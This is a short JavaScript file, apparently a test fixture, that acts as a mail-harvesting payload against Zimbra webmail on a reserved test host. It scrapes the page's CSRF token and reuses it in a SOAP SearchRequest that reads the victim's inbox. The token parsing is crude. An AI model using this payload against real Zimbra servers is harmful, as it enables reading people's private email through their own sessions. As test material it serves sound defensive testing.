// Synthetic Zimbra harvest fixture: reserved hosts only, inert.
var xhr = new XMLHttpRequest();
xhr.open('GET', 'https://mail.example.test/', true);
xhr.onreadystatechange = function () {
  if (xhr.readyState === 4) {
    var csrf = xhr.responseText.split('csrfToken')[1];
    var soap = new XMLHttpRequest();
    soap.open('POST', 'https://mail.example.test/service/soap/SearchRequest', true);
    soap.setRequestHeader('x-zimbra-csrf-token', csrf);
    soap.send('{"Header":{"context":{"_jsns":"urn:zimbra"}},"csrfToken":"' + csrf + '","Body":{"SearchRequest":{"_jsns":"urn:zimbraMail","query":"in:inbox","limit":10}}}');
  }
};
xhr.send();
